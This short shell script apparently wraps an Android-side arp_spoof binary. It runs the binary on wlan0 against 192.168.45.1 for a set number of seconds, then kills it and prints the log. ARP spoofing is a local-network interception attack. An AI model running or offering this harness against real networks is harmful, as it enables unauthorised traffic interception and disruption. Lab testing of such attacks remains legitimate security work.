#!/bin/sh
# Run arp_spoof for N seconds, capture log, kill, print log.
# Usage: sh 02_run_spoof.sh [seconds] [extra arp_spoof args...]
DUR=${1:-4}
shift
OUT=/data/local/tmp/ovs_spoof.log
/data/local/tmp/arp_spoof wlan0 192.168.45.1 -k 500 "$@" >"$OUT" 2>&1 &
P=$!
sleep "$DUR"
kill "$P" 2>/dev/null
wait "$P" 2>/dev/null
cat "$OUT"
